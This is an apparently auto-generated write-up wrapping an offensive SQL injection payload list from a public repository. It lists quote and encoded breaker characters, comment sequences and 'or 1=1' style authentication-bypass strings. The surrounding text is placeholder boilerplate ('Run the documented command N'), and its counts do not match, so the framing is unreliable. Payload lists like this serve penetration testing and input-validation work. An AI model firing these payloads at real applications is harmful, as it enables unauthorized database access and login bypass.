# SQLi query Join and Break

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-65DCC3CD6CF4ECB3`
> Repository: jesusgavancho/Offensive-Payloads
> Original path: SQLi-query-Join-and-Break.md
> Source: https://github.com/jesusgavancho/Offensive-Payloads/blob/a2d1c123c9b2323b94a966a944510b7f9805537c/SQLi-query-Join-and-Break.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for SQLi query Join and Break.

## Concept

Public write-up for SQLi query Join and Break.

## Objective

Reproduce the documented solution for SQLi query Join and Break and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
'
%27
"
%22
#
%23
;
%3B
)
`
')
")
`)
'))
"))
`))
Wildcard (*)
&apos;  # required for XML content
'/*
'/\*
';--
*/

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
%%2727
%25%27

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
#comment
-- comment     [Note the space after the double dash]
/*comment*/
/*! MYSQL Special SQL */

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
--comment
/*comment*/

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
' -- -
'--'
"--"
') or true--
" or "1"="1
" or "1"="1"#
" or "1"="1"/*
"or 1=1 or ""="
") or ("1"="1
") or ("1"="1"--
") or ("1"="1"#
") or ("1"="1"/*
") or "1"="1
") or "1"="1"--
") or "1"="1"#
") or "1"="1"/*

## Source

- Repository: `jesusgavancho/Offensive-Payloads`
- Path: `SQLi-query-Join-and-Break.md`
- Commit: `a2d1c123c9b2323b94a966a944510b7f9805537c`
- URL: https://github.com/jesusgavancho/Offensive-Payloads/blob/a2d1c123c9b2323b94a966a944510b7f9805537c/SQLi-query-Join-and-Break.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
